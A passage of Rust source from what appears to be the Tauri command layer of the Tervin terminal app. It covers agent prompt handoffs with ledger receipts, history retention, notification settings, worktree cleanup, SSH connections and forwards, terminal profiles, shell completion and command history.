            // packet; after "possibly sent", it may.
            if launched {
                e.message.push_str(if e.code == "handoff_not_sent" {
                    " A new Thread was started for it, and nothing was sent to it."
                } else {
                    " A new Thread was started for it."
                });
            }
            e
        })?;
    if let Some(receipt) = &delivered.receipt {
        emit(receipt);
    }
    Ok(delivered.sent)
}

fn not_sent(cause: &str, kept: bool) -> CommandError {
    CommandError::new(
        // Two codes, so a window can tell "send again" from "prepare again" without reading
        // the sentence.
        if kept {
            "handoff_not_sent"
        } else {
            "handoff_forgotten"
        },
        if kept {
            format!("Nothing was sent: {cause}. The packet is still prepared.")
        } else {
            format!(
                "Nothing was sent: {cause}. The packet went with its Thread, which was forgotten \
                 meanwhile; prepare it again."
            )
        },
    )
}

/// Steps after the packet is taken and the receiving session exists: the send, the receipt,
/// and the packet's fate. Free of the window so it can be driven against a real pipe.
pub async fn deliver_handoff(
    store: &block_engine::Store,
    taken: crate::handoff_snapshots::Taken<'_>,
    session: &Arc<dyn agent_runtime::AgentSession>,
    to_thread: &ThreadId,
    identity: tervin_core::AgentIdentity,
    text: String,
) -> Result<HandoffDelivered> {
    let edited = crate::handoff_snapshots::sha256_hex(&text) != taken.snapshot().sha256;
    let built_at = taken.snapshot().built_at;
    // Read before `spend` consumes the snapshot: the receipt's source is the host's record of
    // where the packet was built, and nothing the window sent.
    let from_thread = taken.snapshot().from_thread.clone();
    let tokens_estimate = text
        .chars()
        .count()
        .div_ceil(agent_runtime::handoff::CHARS_PER_TOKEN);
    let sent_sha256 = crate::handoff_snapshots::sha256_hex(&text);
    let to_runtime = identity.display_name.clone();
    match session.send_input(text, Vec::new()).await {
        Ok(sent) => {
            taken.spend();
            let mut receipt_problem = None;
            if sent.handed_over {
                if let Err(e) = record_handoff_run(
                    store,
                    &from_thread,
                    to_thread,
                    &sent.prompt_event,
                    &to_runtime,
                    &sent_sha256,
                    edited,
                ) {
                    receipt_problem = Some(format!(
                        "The packet was handed over, but Tervin could not write it to the ledger \
                         ({e})."
                    ));
                }
            }
            let receipt = if sent.handed_over {
                let event = tervin_core::TervinEvent::new(
                    identity,
                    "Tervin handed over a packet it built".to_string(),
                    tervin_core::EventPayload::HandoffReceived {
                        prompt_event_id: sent.prompt_event.clone(),
                        edited,
                        snapshot_built_at: built_at,
                        from_thread: Some(from_thread),
                    },
                )
                .with_thread(to_thread.clone());
                match store.append_event(&event, None) {
                    Ok(()) => Some(event),
                    Err(e) => {
                        let said = format!(
                            "The packet was handed over, but Tervin could not save the record of \
                             it ({e}), so this Thread will not show it as a packet Tervin built."
                        );
                        receipt_problem = Some(match receipt_problem.take() {
                            Some(earlier) => format!("{earlier} {said}"),
                            None => said,
                        });
                        None
                    }
                }
            } else {
                None
            };
            Ok(HandoffDelivered {
                sent: HandoffSent {
                    thread_id: to_thread.to_string(),
                    prompt_event_id: sent.prompt_event.to_string(),
                    handed_over: sent.handed_over,
                    edited,
                    tokens_estimate,
                    receipt_problem,
                },
                receipt,
            })
        }
        Err(e) => {
            let cause = e.cause().to_string();
            match &e {
                agent_runtime::runtime::RuntimeError::Dispatch {
                    reached: agent_runtime::Reached::NotSent,
                    ..
                } => {
                    let kept = taken.put_back();
                    Err(not_sent(&cause, kept))
                }
                // Possibly sent, and anything unclassified with it: when in doubt, it may
                // have gone, so the packet is spent and nothing claims it arrived.
                _ => {
                    taken.spend();
                    Err(CommandError::new(
                        "handoff_possibly_sent",
                        format!(
                            "The send failed partway ({cause}); Tervin cannot say whether the \
                             agent received the packet. Prepare it again to resend."
                        ),
                    ))
                }
            }
        }
    }
}

/// The ninth moment in `ledger.rs`'s header: a packet a person sent reached an agent. Written
/// only once the adapter handed the bytes over, as the receipt is, and filed under the receiving
/// Thread, whose events hold the receipt the trace draws.
fn record_handoff_run(
    store: &block_engine::Store,
    from_thread: &ThreadId,
    to_thread: &ThreadId,
    prompt_event: &tervin_core::EventId,
    to_runtime: &str,
    sent_sha256: &str,
    edited: bool,
) -> std::result::Result<(), String> {
    use block_engine::run::{Actor, Gate, Outcome, Run};
    let at = tervin_core::now();
    let from = store.get_thread(from_thread).ok().flatten();
    let to = store.get_thread(to_thread).ok().flatten();
    let role = |t: &Option<tervin_core::thread::Thread>| {
        t.as_ref()
            .and_then(|t| t.role.as_ref())
            .map(|r| r.name.clone())
    };
    let intent = serde_json::json!({
        "kind": "handoff",
        "from_thread": from_thread,
        "to_thread": to_thread,
        // The prompt the receipt names: a Thread given several packets has a receipt for each,
        // and a trace draws each one's row from its own Run.
        "prompt_event_id": prompt_event,
        "bundle_sha256": sent_sha256,
        "edited": edited,
        "from_runtime": from.as_ref().map(|t| t.agent.display_name.clone()),
        "to_runtime": to_runtime,
        "from_role": role(&from),
        "to_role": role(&to),
    })
    .to_string();
    let run = Run {
        id: tervin_core::RunId::new(),
        parent_id: None,
        // The person who pressed Launch or Send in the handoff window.
        actor: Actor::Human,
        intent,
        cwd: to.as_ref().map(|t| t.cwd.clone()).unwrap_or_default(),
        repo_root: None,
        worktree: None,
        branch: None,
        // The moment the bytes were handed over, which is the outcome this row records.
        started_at: at,
        ended_at: at,
        exit_code: None,
        outcome: Outcome::Ok,
        // No rule is asked about a person's own press.
        gate: Gate::Ungated,
        thread_id: Some(to_thread.clone()),
        block_id: None,
        cost_json: None,
        task_id: None,
        spec_hash: None,
        role_id: None,
        role_name: None,
    };
    store
        .append_run(&run)
        .map(|_| ())
        .map_err(|e| e.to_string())
}

/// Search past prompts and agent replies.
///
/// The gap this fills: a shell keeps command history, and no agent keeps a searchable
/// record of what you asked it. Sessions end and the conversation goes with them.
#[tauri::command]
pub async fn prompts_search(
    state: State<'_, Arc<AppState>>,
    query: String,
    limit: usize,
) -> Result<Vec<block_engine::PromptHit>> {
    let store = state.store.clone();
    blocking(move || {
        store
            .search_prompts(&query, limit.clamp(1, 500))
            .map_err(CommandError::from)
    })
    .await
}

#[derive(Debug, Serialize)]
pub struct RetentionInfo {
    /// Days of agent history kept. Zero means nothing is pruned.
    pub days: u32,
    pub default_days: u32,
}

#[tauri::command]
pub fn history_retention(state: State<'_, Arc<AppState>>) -> Result<RetentionInfo> {
    Ok(RetentionInfo {
        days: state.read_retention_days().map_err(CommandError::from)?,
        default_days: crate::state::DEFAULT_RETENTION_DAYS,
    })
}

/// Change how long agent history is kept, pruning immediately if it shrank.
///
/// Pruning now rather than at the next launch, because a user who just reduced the
/// window expects the data to be gone — not to be told it will go eventually.
/// The most recent runs, newest first.
///
/// A limit rather than the whole ledger, because this feeds a list somebody scrolls.
/// Verification is the other command and deliberately not folded into this one: checking
/// the seal means walking every row from the first, and a reader that verified on every
/// page would make an ordinary scroll cost the whole file.
#[tauri::command]
pub async fn ledger_recent(
    state: State<'_, Arc<AppState>>,
    limit: Option<usize>,
) -> Result<Vec<block_engine::run::SealedRun>> {
    // Two hundred is the same order as the Blocks list and for the same reason: it is
    // more than anybody scrolls in one sitting and small enough that the read is not felt.
    let limit = limit.unwrap_or(200).min(1000);
    let store = state.store.clone();
    blocking(move || store.recent_runs(limit).map_err(CommandError::from)).await
}

/// Walk the whole ledger and report whether its seals still agree.
///
/// **Tamper-evident, and not signed.** Nothing built on this may describe the result as a
/// signature or the ledger as proof against a determined local attacker: anything that
/// can write the database can recompute the whole chain. What an intact result means is
/// that every row present agrees with the one before it, so an edit inside the chain by
/// something that did not recompute it is named. Rows removed from the end are named
/// against the end the ledger recorded, which anything that can write the file can rewrite.
///
/// On the blocking pool because it reads every row: a ledger is small per row and
/// unbounded in length, and this is the one operation that cannot be paged.
#[tauri::command]
pub async fn ledger_verify(
    state: State<'_, Arc<AppState>>,
) -> Result<block_engine::run::Verification> {
    let store = state.store.clone();
    blocking(move || store.verify_ledger().map_err(CommandError::from)).await
}

/// The notification switches, and whether the system is going to honour them.
///
/// Two fields rather than one, and the second is the honest half. A switch drawn on its
/// own is a control that claims to decide something; where macOS has been told to
/// deliver nothing from Tervin, the switch decides nothing and the user has no way to
/// know that from this surface. `docs/DESIGN.md` rejects silent disabled controls by
/// name, and this is that rule applied to a preference.
#[derive(Debug, Clone, serde::Serialize)]
#[serde(rename_all = "camelCase")]
pub struct NotificationSettings {
    pub prefs: crate::macos::notify::NotificationPrefs,
    pub authorisation: crate::macos::notify::Authorisation,
    /// What to say above the switches, or `None` when there is nothing to add.
    ///
    /// A sentence rather than a flag, for the reason every `CapabilityLevel` in
    /// `macos.rs` carries one: "notifications are unavailable" is a verdict, and what a
    /// reader needs is the thing to do about it.
    pub system_notice: Option<String>,
}

/// Which notifications are switched on, and what macOS has said about delivering them.
#[tauri::command]
pub async fn notification_settings(
    state: State<'_, Arc<AppState>>,
) -> Result<NotificationSettings> {
    let authorisation = crate::macos::notify::authorisation();
    Ok(NotificationSettings {
        prefs: state.notification_prefs(),
        authorisation,
        system_notice: match authorisation {
            crate::macos::notify::Authorisation::Refused => Some(
                "macOS is not delivering notifications from Tervin. These switches still \
                 record what you want; nothing will appear until Tervin is switched on in \
                 System Settings \u{203a} Notifications."
                    .to_string(),
            ),
            crate::macos::notify::Authorisation::NotAsked => Some(
                "macOS has not been asked yet. The permission prompt appears the first \
                 time Tervin has something to post."
                    .to_string(),
            ),
            // Deliberately silent for `Unknown`, which is the answer every development
            // build gives: a process with no application bundle has no notification
            // centre to ask, and a notice on every `tauri dev` run would train people to
            // ignore the one that matters. The macOS capability row states it instead.
            crate::macos::notify::Authorisation::Unknown
            | crate::macos::notify::Authorisation::Granted => None,
        },
    })
}

/// Record which notifications the user wants.
///
/// Takes all four together rather than one switch at a time, because they are stored as
/// one row: a per-switch command would read, modify and write, and two of them racing
/// would lose one of the answers.
#[tauri::command]
pub async fn notification_settings_save(
    state: State<'_, Arc<AppState>>,
    prefs: crate::macos::notify::NotificationPrefs,
) -> Result<NotificationSettings> {
    state
        .set_notification_prefs(prefs)
        .map_err(CommandError::from)?;
    notification_settings(state).await
}

#[tauri::command]
pub async fn history_set_retention(state: State<'_, Arc<AppState>>, days: u32) -> Result<usize> {
    set_history_retention(state.inner().clone(), days).await
}

/// The body of [`history_set_retention`].
pub async fn set_history_retention(state: Arc<AppState>, days: u32) -> Result<usize> {
    // A year is the ceiling: beyond that the setting is indistinguishable from "keep
    // everything", which `0` already says more clearly.
    let days = days.min(365);
    // Both writes off the worker, which a locked database would otherwise hold past a hook's
    // five seconds (#499).
    blocking(move || {
        state
            .store
            .kv_set(crate::state::RETENTION_KEY, &days.to_string())
            .map_err(CommandError::from)?;
        if days == 0 {
            return Ok(0);
        }
        // A held session keeps its record however quiet it has been: the window draws and
        // ends it from its row (#355).
        state
            .handoff_snapshots
            .prune(&state.store, days, &state.threads)
            .map_err(CommandError::from)
    })
    .await
}

#[tauri::command]
pub async fn threads_list(
    state: State<'_, Arc<AppState>>,
    limit: usize,
) -> Result<Vec<tervin_core::thread::Thread>> {
    let store = state.store.clone();
    blocking(move || {
        store
            .list_threads(limit.min(500))
            .map_err(CommandError::from)
    })
    .await
}

/// Stop a Thread, and decide what to do with the worktree it was working in.
///
/// The end of life for a Thread worktree, stated once here because "decide,
/// implement, and say which" is the whole of what the spec asks for. A clean
/// worktree is removed and its branch deleted; a dirty one is kept, whole, with its
/// path and how much is in it in the returned [`WorktreeOutcome`]. Tervin never
/// passes `--force`: throwing away an agent's uncommitted work is a decision for the
/// person whose repository it is, taken on a worktree that has been named.
///
/// A kept worktree stays in [`AppState::worktrees`] although its Thread is gone. The
/// registry is what lets `git_status` and the file explorer look outside the project,
/// and the reason the checkout was kept — there is work in it — is exactly the reason
/// someone needs to be able to look at it.
#[tauri::command]
pub async fn thread_stop(
    state: State<'_, Arc<AppState>>,
    thread_id: String,
) -> Result<WorktreeOutcome> {
    let id = ThreadId::from_external(thread_id);
    let _verdict = state.verdicts.lock().await;
    // A Thread the person stopped is not offered back after a restart. Cleared first, and a
    // failure only logged, so a busy database never leaves a Stop half done.
    {
        let store = state.store.clone();
        let id = id.clone();
        if let Err(e) = blocking(move || Ok(store.set_thread_launch(&id, None)?)).await {
            tracing::warn!(
                "a stopped Thread's launch record was not cleared: {}",
                e.message
            );
        }
    }
    crate::work::stop_before_retirement(crate::work::verdict_host(&state), &id).await?;
    state.rules.clear_task_grants(&id);

    // After the shutdown, not before: git counts what is on disk, and a process still
    // writing to the worktree would be counted mid-write.
    let Some(worktree) = state.thread_worktree(&id) else {
        return Ok(WorktreeOutcome::None);
    };
    let git = state.git.clone();
    let board = state.work.clone();
    let retiring = id.clone();
    let outcome = blocking(move || {
        crate::work::retire_unowned_worktree(&board, &git, &worktree, Some(&retiring))
    })
    .await?;
    if !matches!(outcome, WorktreeOutcome::Kept { .. }) {
        state.worktrees.write().remove(&id);
    }
    Ok(outcome)
}

// ============================================================ environment

#[derive(Debug, Serialize)]
pub struct ShellEnvironment {
    pub shell: Option<Shell>,
    pub integration: Vec<IntegrationStatus>,
    pub aliases: ShellAliases,
    pub project_root: String,
    /// What the board calls this project: `project_root` with its links resolved. A window
    /// sends it back with a Task, so one filed after a switch is refused.
    pub project_key: String,
    pub home: Option<String>,
    pub notices: Vec<String>,
    /// The shell there is no completion driver for, when the user runs one.
    ///
    /// `None` for zsh, bash and fish, and that absence is deliberate: a row saying a
    /// driver exists would be a capability claimed from configuration, and whether the
    /// shell has anything to offer is only known once one has been asked. Only the
    /// shortfall is stated here, which is the direction the honesty rule allows without
    /// evidence.
    pub completion: Option<shell_integration::UndrivableShell>,
    /// Which process owns this session's pseudo-terminals, and why it is that one.
    ///
    /// Here rather than on the spawn response because it is a fact about the session and
    /// not about a pane: every pane in this window has the same supervisor, and a user
    /// asking "does anything survive me closing this?" is asking it once. It sits beside
    /// the shell-integration rows for the same reason those are there — both are standing
    /// statements about what this Tervin can and cannot do on this machine.
    pub supervisor: crate::state::SupervisorStatus,
    /// The version this build was compiled as, for Settings → About.
    ///
    /// Carried on the environment rather than by a command of its own because it is
    /// the same kind of fact as everything else here, a standing statement about this
    /// build, and because the screen that shows it already reads this response. What it
    /// answers is "which build am I running", which somebody who compiled this tree
    /// themselves has no other way to ask.
    pub version: String,
}

/// Whether the daemon answers now (spec 016 E7). Read-only, on a connection of its own:
/// [`crate::state::probe_daemon`]. A window that owns its own PTYs answers `no_daemon`.
#[tauri::command]
pub async fn daemon_status(state: State<'_, Arc<AppState>>) -> Result<crate::state::DaemonStatus> {
    let shared = state.inner().clone();
    blocking(move || Ok(shared.terminals.daemon_status())).await
}

#[tauri::command]
pub async fn environment(state: State<'_, Arc<AppState>>) -> Result<ShellEnvironment> {
    let dir = tervin_core::paths::shell_dir();
    let project_root = state.project_root().display().to_string();
    let app = state.inner().clone();

    blocking(move || {
        let integration = shell_integration::ALL_SHELLS
            .into_iter()
            .map(|s| shell_integration::status(s, &dir))
            .collect();
        // Resolved inside the blocking pool because it stats the search path for a
        // shell binary, and recorded as it is read — so the notice exists for a user
        // who opens Tervin under nushell and never presses ⌘E. Read before the notices
        // are copied, or the line it just wrote would not be in the list it returns
        // until the next refresh.
        let completion = app.completion_degradation();
        Ok(ShellEnvironment {
            shell: Shell::from_env(),
            integration,
            aliases: crate::aliases_snapshot(),
            project_key: crate::work::project_key(Path::new(&project_root)),
            project_root,
            home: dirs::home_dir().map(|p| p.display().to_string()),
            notices: app.startup_notices.read().clone(),
            completion,
            // Read from the supervisor in force rather than from a setting: which one
            // this is was decided at launch by whether a daemon answered, and a stored
            // preference would report a capability from configuration.
            supervisor: app.terminals.status(),
            version: env!("CARGO_PKG_VERSION").to_string(),
        })
    })
    .await
}

// ============================================================ connections

/// What Tervin could learn about reaching one SSH host.
///
/// On demand only, and per host. A `~/.ssh/config` can name a hundred machines across
/// several networks, so probing them all on open would be a port scan of the user's
/// infrastructure — slow, noisy in someone's logs, and quite possibly a conversation with
/// their security team.
#[tauri::command]
pub async fn ssh_probe(alias: String) -> Result<session_manager::Reachability> {
    blocking(move || {
        let config = session_manager::SshConfig::load();
        let Some(host) = config.get(&alias).cloned() else {
            return Ok(session_manager::Reachability::Skipped {
                reason: format!("{alias} is not in your SSH config"),
            });
        };
        Ok(session_manager::probe(&host))
    })
    .await
}

/// Which SSH keys the agent is holding, and what that means per host.
///
/// One call for the whole list rather than one per host: `ssh-add -l` is a single question
/// and asking it once per host would be the same answer many times over.
#[tauri::command]
pub async fn ssh_key_status() -> Result<Vec<(String, session_manager::KeyStatus)>> {
    blocking(move || {
        let agent = session_manager::agent_state();
        let config = session_manager::SshConfig::load();
        Ok(config
            .hosts
            .iter()
            .map(|host| {
                (
                    host.alias.clone(),
                    session_manager::key_status(host, &agent),
                )
            })
            .collect())
    })
    .await
}

/// Everything Tervin can attach a pane to.
///
/// Blocking: it reads `~/.ssh/config` and shells out to tmux, so it runs on the
/// blocking pool rather than the async runtime.
#[tauri::command]
pub async fn connections() -> Result<session_manager::Connections> {
    blocking(move || Ok(session_manager::Connections::discover())).await
}

/// Resolve a session into the command that opens it, without running it.
///
/// Separate from `pty_spawn` so the UI can show exactly what will run, an SSH
/// host or a tmux attach, before anything starts.
#[tauri::command]
pub async fn connection_launch_spec(
    kind: session_manager::SessionKind,
    cwd: Option<String>,
) -> Result<session_manager::LaunchSpec> {
    blocking(move || {
        let shells = session_manager::discover_shells();
        Ok(session_manager::resolve(&kind, &shells, cwd))
    })
    .await
}

/// The connections the user has named.
///
/// Each comes back with the command it would run *now*, resolved through the same
/// `session-manager` call the previews and the launch use, so a row cannot show one
/// command and open another.
#[tauri::command]
pub async fn connection_profiles(
    state: State<'_, Arc<AppState>>,
) -> Result<crate::connection_profiles::SavedConnections> {
    let store = state.store.clone();
    blocking(move || {
        let shells = session_manager::discover_shells();
        crate::connection_profiles::load(&store, &shells).map_err(CommandError::from)
    })
    .await
}

/// Name a connection, or rename the one with this id.
///
/// Errors carry the reason as a sentence for the user — an unnamed connection, or a
/// directory the session would ignore — rather than a code the UI would have to
/// translate.
#[tauri::command]
pub async fn connection_profile_save(
    state: State<'_, Arc<AppState>>,
    profile: session_manager::ConnectionProfile,
) -> Result<crate::connection_profiles::SavedConnections> {
    let store = state.store.clone();
    blocking(move || {
        let shells = session_manager::discover_shells();
        crate::connection_profiles::save(&store, profile, &shells)
            .map_err(|e| CommandError::new("invalid", e))
    })
    .await
}

/// The terminal profile set, plus the file it is kept in.
///
/// The path is here rather than composed in the UI because the config directory differs
/// by platform — the same reason [`theme_export`] returns the file it wrote. Settings
/// invites the user to edit this file by hand, and an invitation that names the wrong
/// path is worse than none.
#[derive(Debug, Serialize)]
pub struct TerminalProfiles {
    pub path: String,
    pub default_profile: Option<String>,
    pub profiles: Vec<session_manager::TerminalProfile>,
}

/// The terminal profiles in force, as `terminals.toml` says they are.
///
/// Read from memory rather than from disk: the file is re-read by
/// [`crate::config_watch`] when it changes, and reading it here as well would give
/// Settings a second answer that could disagree with the one every launch uses.
#[tauri::command]
pub fn terminal_profiles(state: State<'_, Arc<AppState>>) -> TerminalProfiles {
    let config = state.terminal_profiles.read();
    TerminalProfiles {
        path: session_manager::TerminalProfileConfig::path()
            .display()
            .to_string(),
        default_profile: config.default_profile.clone(),
        profiles: config.profiles.clone(),
    }
}

/// Replace the terminal profile set, writing `terminals.toml`.
///
/// Refused with a sentence for the user rather than a code — a profile with arguments
/// and no program to pass them to, two profiles sharing an id, a default naming a
/// profile that is not there. Each of those would otherwise be stored and then
/// silently do nothing.
#[tauri::command]
pub fn terminal_profiles_save(
    state: State<'_, Arc<AppState>>,
    profiles: Vec<session_manager::TerminalProfile>,
    default_profile: Option<String>,
) -> Result<String> {
    let config = session_manager::TerminalProfileConfig {
        default_profile,
        profiles,
    };
    if let Some(problem) = config.problem() {
        return Err(CommandError::new("invalid", problem));
    }
    let path = config
        .save()
        .map_err(|e| CommandError::new("save_terminal_profiles", e))?;
    *state.terminal_profiles.write() = config;
    Ok(path.display().to_string())
}

/// Resolve a terminal profile into the command that opens it, without running it.
///
/// Separate from `pty_spawn` for the reason [`connection_launch_spec`] is: the palette
/// and Settings show what will run before anything starts. Resolved on every read
/// rather than at save time, so a login shell that moved between `/usr/bin` and
/// Homebrew changes what the row previews instead of silently running the old answer.
#[tauri::command]
pub fn terminal_profile_launch_spec(
    state: State<'_, Arc<AppState>>,
    id: String,
    cwd: Option<String>,
) -> Result<session_manager::TerminalLaunch> {
    let profiles = state.terminal_profiles.read();
    let profile = profiles.get(&id).ok_or_else(|| {
        CommandError::new("unknown_profile", format!("No terminal profile `{id}`"))
    })?;
    // Synchronous, and it touches no filesystem: a profile that names no program leaves
    // the login shell for `pty_spawn` to open, so there is nothing here to discover.
    Ok(profile.to_launch(cwd))
}

#[tauri::command]
pub async fn connection_profile_delete(
    state: State<'_, Arc<AppState>>,
    id: String,
) -> Result<crate::connection_profiles::SavedConnections> {
    let store = state.store.clone();
    blocking(move || {
        let shells = session_manager::discover_shells();
        crate::connection_profiles::delete(&store, &id, &shells).map_err(CommandError::from)
    })
    .await
}

/// Start the ssh connection that carries a host's declared forwards.
///
/// A user's click on a row the panel drew from their own config — the same consent
/// as opening the host in a pane, so it takes the same path as [`connections`]:
/// no gate, one spawn, and the reply claims only what `try_wait` observed. The
/// invocation is `session_manager::ssh::forward_args` — argued there — with the
/// program resolved through `tervin_core::binaries` like every other spawn.
#[tauri::command]
pub async fn ssh_forward_start(alias: String) -> Result<crate::connection_profiles::ForwardRun> {
    blocking(move || {
        crate::connection_profiles::forward_start(&alias)
            .map_err(|e| CommandError::new("forward", e))
    })
    .await
}

/// Stop a forward connection: kill the child, reap it, report what was observed.
#[tauri::command]
pub async fn ssh_forward_stop(alias: String) -> Result<crate::connection_profiles::ForwardRun> {
    blocking(move || {
        crate::connection_profiles::forward_stop(&alias)
            .map_err(|e| CommandError::new("forward", e))
    })
    .await
}

/// Every forward connection this process holds, each observed at answer time.
///
/// Synchronous and cheap — `try_wait` per child, no filesystem — so the panel can
/// poll it while anything is running without occupying the blocking pool.
#[tauri::command]
pub fn ssh_forwards_status() -> Vec<crate::connection_profiles::ForwardRun> {
    crate::connection_profiles::forwards_status()
}

/// What the file explorer can claim about SFTP, declared where the panel reads it.
///
/// The declaration lives in Rust rather than in the component so the note is a
/// `CapabilityLevel::Partial`, which cannot exist without one — see
/// `connection_profiles::sftp_capability` for the argument.
#[tauri::command]
pub fn sftp_capability() -> tervin_core::CapabilityLevel {
    crate::connection_profiles::sftp_capability()
}

#[tauri::command]
pub async fn shell_integration_install(shell: Shell) -> Result<shell_integration::InstallOutcome> {
    let dir = tervin_core::paths::shell_dir();
    blocking(move || shell_integration::install(shell, &dir).map_err(CommandError::from)).await
}

#[tauri::command]
pub async fn shell_integration_uninstall(shell: Shell) -> Result<bool> {
    blocking(move || shell_integration::uninstall(shell).map_err(CommandError::from)).await
}

/// Re-read aliases, for the settings pane's refresh action.
#[tauri::command]
pub async fn aliases_reload() -> Result<ShellAliases> {
    blocking(move || Ok(crate::reload_aliases())).await
}

/// Expand a command the way the shell would, for previews and re-runs.
#[tauri::command]
pub fn alias_expand(command: String) -> shell_integration::Expansion {
    crate::aliases_snapshot().expand_command_line(&command)
}

// ========================================================== path completion

/// Complete a path against the project index.
///
/// `relative_to` scopes results to a subdirectory, which is how a pane's own
/// working directory is honoured — completing in `crates/` should not offer `ui/`
/// paths. Reads an in-memory snapshot, so it is safe to call on every keystroke.
#[tauri::command]
pub async fn path_complete(
    state: State<'_, Arc<AppState>>,
    query: String,
    want: file_index::Want,
    relative_to: Option<String>,
    limit: usize,
) -> Result<Vec<file_index::Completion>> {
    let files = state.files.clone();
    blocking(move || Ok(files.complete(&query, want, relative_to.as_deref(), limit.clamp(1, 200))))
        .await
}

/// What the user's own shell offers for a command line.
///
/// `line` is the line as typed — `git commit -` — and `cwd` is the directory it was
/// typed in, which decides the answer as much as the line does: `git checkout `
/// outside a repository offers nothing at all. A missing `cwd` falls back to the open
/// project rather than to Tervin's own process directory, which under `tauri dev` is
/// whichever crate the binary was run from.
///
/// Which shell is asked follows the user's own `$SHELL`: zsh, bash and fish each have
/// a driver, and anything else is refused with `completion_unsupported` and a reason
/// rather than with an empty list. `support` on the answer is the other half of that
/// honesty — bash can be driven perfectly and still have nothing registered, and the
/// note says which, so the UI is never left showing an empty menu with no account of
/// why it is empty.
///
/// A shell there is no driver for is also **stated once outside the menu**, which is
/// 03.6: [`AppState::shell_completions`] records the sentence in `startup_notices`,
/// which refuses a string it already holds, so typing against an undrivable shell all
/// afternoon leaves one line rather than one per keystroke. The same fact is a row in
/// Settings → Shell integration, from [`environment`], for the user who never opens the
/// menu at all.
///
/// Nothing here is guessed: the answer is whatever the user's own shell already knows.
/// It is slow — 180–510 ms under zsh, which needs a pty, an interactive shell and a
/// `compinit` — so it goes through the blocking pool, and the cache behind it is what
/// makes a second identical prefix free.
///
/// **One binary can be executed, and only on the user's say-so.** With
/// [`HELP_PARSING_KEY`] turned on, a line the shell had *nothing* for falls back to
/// running `<command> --help` and reading the flags out of it; the answer then carries
/// `help_program` naming what was run. The setting is read here, on every request,
/// rather than cached in memory: it decides whether Tervin starts processes, so turning
/// it off has to take effect on the next keystroke rather than on the next launch.
#[tauri::command]
pub async fn shell_complete(
    state: State<'_, Arc<AppState>>,
    line: String,
    cwd: Option<String>,
) -> Result<shell_integration::ShellCompletions> {
    let app = state.inner().clone();
    let project = state.project_root();
    blocking(move || {
        // An empty string is a pane that has not learned its directory yet, not a
        // directory; treating it as one spawns a shell in nowhere and reports the
        // failure as if the shell had none to offer.
        let cwd = cwd
            .filter(|c| !c.is_empty())
            .map(PathBuf::from)
            .unwrap_or(project);
        // A row that cannot be read is a row that is not there, and both mean off. The
        // failure mode of guessing the other way is that a database error starts
        // running the user's binaries.
        let stored = app.store.kv_get(HELP_PARSING_KEY).ok().flatten();
        let help = HelpParsing::from_setting(stored.as_deref());
        app.shell_completions(
            // The user's own shell, read here rather than inside the state so the value
            // that decided the answer is the one this request was made under. Everything
            // below takes it as an argument for the same reason.
            &std::env::var("SHELL").unwrap_or_default(),
            &line,
            &cwd,
            help,
            shell_integration::completion::DEFAULT_TIMEOUT,
        )
        .map_err(completion_error)
    })
    .await
}

/// Where the user's answer about `--help` parsing is kept.
///
/// Written by the Settings toggle in `ui/src/surfaces/settings/terminal.tsx`, which reads
/// the key through `api.HELP_PARSING_KEY` and spells it the same way. There is no shared
/// source for it across the two languages, so the pair is held together by
/// `the_help_parsing_setting_is_off_until_it_is_stored` here and by the Settings test on
/// the other side.
///
/// Absent means off, and nothing writes a default row at startup. That keeps "off" and
/// "never asked" the same behaviour while leaving them distinguishable in the database,
/// which is what a later slice would need to offer this once rather than never.
pub const HELP_PARSING_KEY: &str = "completion.help_parsing";

/// A completion failure, with a code the UI can tell the cases apart by.
///
/// The distinction is 03.6's: a shell Tervin cannot drive is a standing fact worth
/// saying once, while a shell that ran out of time is one slow answer and worth saying
/// nothing about. Collapsing them into one message would make Tervin report the user's
/// shell as unsupported on the strength of a busy machine.
///
/// `completion_unsupported` is read in `CompletionMenu.tsx`, which drops the
/// "could not complete this line" phrasing for it — nothing about the line failed, and
/// the next keystroke will read the same — and keeps it for the three codes that
/// describe an attempt. The standing version of that statement is the notice and the
/// Settings row; this is the per-request one.
///
/// None of the four is an empty answer, and that is what this function is really for:
/// a failure that arrived as `Ok(no candidates)` would be drawn as "your shell was
/// asked and offered nothing", which is a claim about the user's completion system
/// rather than about Tervin.
fn completion_error(e: shell_integration::CompletionError) -> CommandError {
    use shell_integration::CompletionError as Failure;
    let code = match e {
        Failure::Unsupported { .. } => "completion_unsupported",
        Failure::TimedOut => "completion_timeout",
        Failure::Io(_) => "completion_failed",
        // Its own code rather than `completion_failed`: the shell ran and answered
        // here, and a surface that later wants to say so — or to count how often the
        // driver loses an answer it was given — cannot recover that from an IO error.
        Failure::Unreadable { .. } => "completion_unreadable",
    };
    CommandError::new(code, e)
}

/// A saved command, with its holes already worked out for the UI.
#[derive(Debug, Serialize)]
pub struct SavedCommandView {
    #[serde(flatten)]
    pub command: block_engine::SavedCommand,
    /// Parsed here rather than in the UI, so one parser decides what a hole is. A second
    /// implementation in TypeScript would eventually disagree with this one, and the
    /// disagreement would show up as a corrupted command.
    pub parameters: Vec<block_engine::Parameter>,
}

#[tauri::command]
pub async fn saved_commands(state: State<'_, Arc<AppState>>) -> Result<Vec<SavedCommandView>> {
    let store = state.store.clone();
    blocking(move || {
        Ok(store
            .saved_commands()
            .map_err(CommandError::from)?
            .into_iter()
            .map(|command| SavedCommandView {
                parameters: block_engine::saved::parameters(&command.template),
                command,
            })
            .collect())
    })
    .await
}

/// One command from history, ranked and with its last outcome.
#[derive(Debug, Serialize)]
pub struct CommandSuggestion {
    pub command: String,
    pub uses: u32,
    pub age_hours: u32,
    /// True when the most recent run failed, which is worth seeing before rerunning it.
    pub failed_last_time: bool,
}

/// Commands you have run, ranked for a query.
///
/// What a shell's own `Ctrl-R` cannot do: it searches one shell's history, on one machine,
/// with no idea whether the command worked. This searches everything Tervin has recorded,
/// across panes and projects, and says whether it succeeded last time.
///
/// Same two signals as the directory picker, combined rather than chosen between: the fuzzy
/// score and frecency.
#[tauri::command]
pub async fn command_history(
    state: State<'_, Arc<AppState>>,
    query: String,
    project: Option<String>,
    limit: usize,
) -> Result<Vec<CommandSuggestion>> {
    let store = state.store.clone();
    blocking(move || {
        let hits = store
            .command_history(project.as_deref(), limit.clamp(1, 200))
            .map_err(|e| CommandError::new("command_history", e))?;

        let query = query.trim().to_string();
        let mut matcher = file_index::fuzzy::Matcher::default();
        let mut scored: Vec<(f64, block_engine::CommandHit)> = Vec::new();
        for hit in hits {
            let score = if query.is_empty() {
                hit.frecency()
            } else {
                match matcher.score(&query, &hit.command) {
                    Some(m) => f64::from(m.score) + hit.frecency(),
                    None => continue,
                }
            };
            scored.push((score, hit));
